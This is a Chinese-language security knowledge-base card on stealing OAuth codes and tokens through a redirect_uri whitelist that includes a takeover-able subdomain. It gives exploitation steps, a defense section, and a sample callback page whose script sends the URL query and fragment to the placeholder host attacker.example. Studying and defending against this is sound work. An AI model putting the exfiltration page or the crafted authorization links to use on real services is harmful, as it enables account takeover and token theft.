---
id: web-generic-oauth-redirect-whitelist-hijacked-subdomain-token-theft
title: OAuth 回调白名单包含可被劫持子域：接管子域后把授权回调指向受控页面，截获 code/token 泄露
type: scenario
domain: web
path: web/generic/oauth
technique: oauth-redirect-whitelist-hijacked-subdomain-token-theft
tags:
- oauth
- redirect-uri
- subdomain-takeover
- token-theft
- authorization-code
- account-takeover
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T19:20:21+08:00'
  notes: 已对照原文核对：OAuth 回调白名单机制与『子域在白名单时可把用户重定向到该子域从而可能泄露 OAuth 令牌』的原文表述一致；卡内补充的授权码/隐式流程与 PKCE 边界标注为推演；原文无 PoC，卡内已注明示意；dedup_review 对 likely_duplicate web-generic-oauth-arbitrary-redirect-uri-code-theft（无白名单任意域回跳）与 subdomain-referer-code-leak（后缀校验+Referer 侧漏）的区分成立，--force 合理（未实测）
url: /docs/web/generic/oauth/web-generic-oauth-redirect-whitelist-hijacked-subdomain-token-theft/
draft: false
kb_aliases:
- OAuth 子域白名单接管
- redirect_uri 子域接管
- OAuth token 泄露 子域
- oauth whitelisted subdomain takeover
- OAuth 回调子域劫持
---

## 一句话结论

OAuth 流程用 `redirect_uri` 白名单决定「允许把授权结果回调到哪些地址」。如果白名单把某个子域纳入（或按域名后缀放行子域），而该子域可被接管，攻击者就能在自己的 OAuth 授权链接里用该子域作为 `redirect_uri`；受害者完成授权后，提供方把授权码/令牌回调到攻击者控制的子域页面，被其 JS 读取并外带，导致 OAuth 令牌泄露与账号接管。

## 原理

- OAuth 2.0 授权服务器按预先注册的 `redirect_uri` 白名单校验回调地址（RFC 6749 要求精确匹配，但实践中常配置为域名/后缀放行）。
- 白名单信任的是域名；如果白名单里有子域且该子域可被接管（悬空 DNS 等），攻击者接管后就能在该子域上托管回调页面，接收 OAuth 响应。
- 授权码模式下 `code` 出现在回调 URL 查询串，被攻击者页面 JS 读走；隐式/混合模式下 token 在 fragment（`#` 后），JS 同样可直接读 `location.hash`。
- 原文表述：OAuth 流程有白名单机制，开发者指定可接受的回调 URI——「在子域名被列入白名单的情况下，你可以在 OAuth 流程中将用户重定向到你的子域名，从而可能泄露他们的 OAuth 令牌」。
- **边界**：授权码需要客户端凭据（`client_secret` 或 PKCE verifier）才能换取 token；公共客户端 + PKCE 时攻击者仅拿 code 未必能换到 token；若客户端为 confidential 且攻击者同时拿到 secret、流程为 implicit/hybrid、或回调直接把 token 放在 URL，泄露即可利用。原文用「可能泄露」措辞。

## 触发条件

- OAuth 应用的 `redirect_uri` 白名单包含目标的可被接管子域（具体 host 或按后缀放行）。
- 攻击者能接管该子域并在其上托管可执行 JS 的页面。
- OAuth 流程的授权响应会把 code 或 token 交给该回调（授权码、隐式 token、id_token）。
- 受害者已登录身份提供方（或愿意登录并授权）。

## 利用步骤

1. 枚举目标 OAuth 客户端及 `redirect_uri` 白名单（授权请求报错信息、前端代码、SSO 跳转参数、文档）。
2. 确认白名单是否含子域/按后缀匹配；对相关子域做接管排查（DNS 悬空、默认 404、能否重新声明）找可接管者。
3. 在接管的子域上部署回调页面（如 `/callback`），读取 `location.search` 与 `location.hash` 并外带到攻击者服务器。
4. 构造授权链接：`https://idp.example/oauth/authorize?client_id=<target>&redirect_uri=https://hijacked.example/callback&response_type=code&scope=...&state=...`，发给受害者。
5. 受害者授权后，提供方回调到攻击者子域；页面 JS 读取 code/token 并发送到攻击者服务器。
6. 用 code 到 token 端点换取令牌（视客户端类型/PKCE 判断可行性）；用 token 访问目标资源/账号验证。
7. 报告：授权链接、回调页面、捕获的 code/token 及访问结果。

## PoC

被接管的子域上的回调页（示意）：

```html
<html><body><script>
location.replace('https://attacker.example/log?d=' +
  encodeURIComponent(location.search + location.hash));
</script></body></html>
```

授权链接骨架：

```text
https://idp.example/oauth2/authorize?client_id=TARGET_CLIENT
  &redirect_uri=https%3A%2F%2Fhijacked.target.example%2Fcallback
  &response_type=code&scope=openid%20profile%20email&state=x
```

说明：原文仅给出概念性描述（一句话），无 PoC；以上为最小结构示意。隐式流程 token 直接在 `#` 后可用；授权码能否换取 token 需按客户端类型（confidential/PKCE）确认。

## 变体与关联

- OAuth `redirect_uri` 只校验主域放行任意子域 + Referer 泄露 code：[[web-generic-oauth-subdomain-redirect-uri-referer-code-leak]]
- OAuth `redirect_uri` 未做白名单校验：[[web-generic-oauth-arbitrary-redirect-uri-code-theft]]
- OAuth `redirect_uri` 前缀/userinfo 绕过：[[web-generic-oauth-redirect-uri-prefix-userinfo-two-step-host-bypass]]
- 核心接管手法：[[web-generic-subdomain-takeover-dangling-dns-saas-custom-domain-claim]]
- 边界：`redirect_uri` 精确匹配完整 URL 且不含子域时无效；授权码 + PKCE（且无 client_secret 泄露）时拿到 code 不一定能换取 token；需要用户授权。

## 检测与防御

- `redirect_uri` 采用完整 URL 精确匹配；不要把可被接管的子域或通配子域放进白名单。
- 强制 PKCE；授权码一次性、短生命周期；对回调来源和异常 `redirect_uri` 做日志与告警。
- 子域资产治理与接管监控（DNS、证书透明度）；OAuth 客户端配置定期审计。
- 检测信号：授权请求的 `redirect_uri` 命中不常用子域；回调后立即出现异常 token 使用。
